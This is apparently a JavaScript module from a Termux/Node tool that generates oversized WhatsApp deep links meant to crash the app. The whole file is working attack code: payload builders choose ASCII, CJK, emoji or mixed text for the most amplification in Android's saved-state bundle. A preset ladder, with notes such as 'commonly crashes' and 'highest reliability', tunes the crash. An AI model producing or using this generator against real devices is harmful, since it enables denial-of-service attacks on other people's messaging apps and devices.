// language: JavaScript, file: lib/payload.js, target: Termux / Node 18+
// Oversized deep-link payload builder.
// Sizes are in BYTES of the raw text that WhatsApp will receive (decoded).

/**
 * Build a raw text payload of approximately `sizeBytes` UTF-8 bytes.
 * Patterns differ in per-character serialization cost inside Android's
 * SavedState Bundle:
 *   ascii  — 1-byte chars, baseline
 *   cjk    — 3-byte UTF-8 chars, 2-byte UTF-16 (higher bundle cost)
 *   emoji  — 4-byte UTF-8, surrogate pair (highest bundle cost)
 *   mixed  — blend of emoji + ascii for maximal amplification
 */
function buildRaw(sizeBytes, pattern = 'ascii') {
  if (sizeBytes <= 0) return '';
  if (pattern === 'ascii') {
    return 'A'.repeat(sizeBytes);
  }
  if (pattern === 'cjk') {
    // each CJK char is 3 UTF-8 bytes
    return '中'.repeat(Math.floor(sizeBytes / 3));
  }
  if (pattern === 'emoji') {
    // each emoji is 4 UTF-8 bytes, 2 UTF-16 code units
    return '😀'.repeat(Math.floor(sizeBytes / 4));
  }
  if (pattern === 'mixed') {
    // 40% emoji + 60% ascii — highest amplification per URL byte
    const emojiBytes = Math.floor(sizeBytes * 0.4);
    const emojiCount = Math.floor(emojiBytes / 4);
    const asciiBytes = sizeBytes - emojiCount * 4;
    return '😀'.repeat(emojiCount) + 'A'.repeat(asciiBytes);
  }
  throw new Error(`unknown pattern: ${pattern}`);
}

/**
 * Build the final deep link.
 * Both api.whatsapp.com/send?text= and wa.me/?text= route to the same handler.
 * api.whatsapp.com is the one referenced in the published research.
 */
function buildUrl(rawText) {
  const encoded = encodeURIComponent(rawText);
  return `https://api.whatsapp.com/send?text=${encoded}`;
}

/**
 * Convenience — take a target raw size, produce a fully described payload.
 */
function buildPayload(sizeBytes, pattern = 'ascii') {
  const raw = buildRaw(sizeBytes, pattern);
  const url = buildUrl(raw);
  const rawBytes = Buffer.byteLength(raw, 'utf8');
  const urlBytes = Buffer.byteLength(url, 'utf8');
  // Empirical amplification of serialized SavedState vs raw input is ~20x.
  // The actual number depends on device + WA version, so treat as estimate.
  const estSerialized = Math.floor(rawBytes * 20.6);
  return {
    pattern,
    rawBytes,
    urlBytes,
    estSerializedBytes: estSerialized,
    estSerializedMB: (estSerialized / (1024 * 1024)).toFixed(2),
    url,
    raw,
  };
}

/**
 * Presets keyed by the raw size (the value that actually lands in the
 * compose field). Progressive ladder for threshold discovery.
 */
const PRESETS = [
  { label: '10 KB',  size: 10 * 1024,  note: 'baseline — usually no crash' },
  { label: '20 KB',  size: 20 * 1024,  note: 'low end — sometimes crashes' },
  { label: '40 KB',  size: 40 * 1024,  note: 'mid — commonly crashes' },
  { label: '60 KB',  size: 60 * 1024,  note: 'high — usually crashes' },
  { label: '80 KB',  size: 80 * 1024,  note: 'research value — 1.66 MB serialized' },
  { label: '100 KB', size: 100 * 1024, note: 'above research — highest reliability' },
  { label: '120 KB', size: 120 * 1024, note: 'overkill — may hit browser URL limits' },
];

module.exports = { buildRaw, buildUrl, buildPayload, PRESETS };
